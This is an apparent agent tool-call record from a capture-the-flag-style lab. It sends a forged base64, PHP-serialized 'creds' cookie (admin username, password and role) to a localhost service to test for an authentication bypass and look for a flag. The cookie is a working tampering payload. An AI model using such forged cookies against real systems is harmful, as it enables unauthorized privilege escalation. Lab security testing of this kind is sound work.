# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试添加role=admin字段的PHP序列化Cookie

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for flag or auth bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: creds=YTozOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjU6ImFkbWluIjtzOjQ6InJvbGUiO3M6NToiYWRtaW4iO30=","https":"auto","keyword":"flag","method":"GET","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32827/index.php"},"human_readable_thought":"测试添加role=admin字段的PHP序列化Cookie","identifier":"php_serial_cookie_role_admin","next_movements":[{"id":"test_auth_bypass","op":"doing"}]}
```

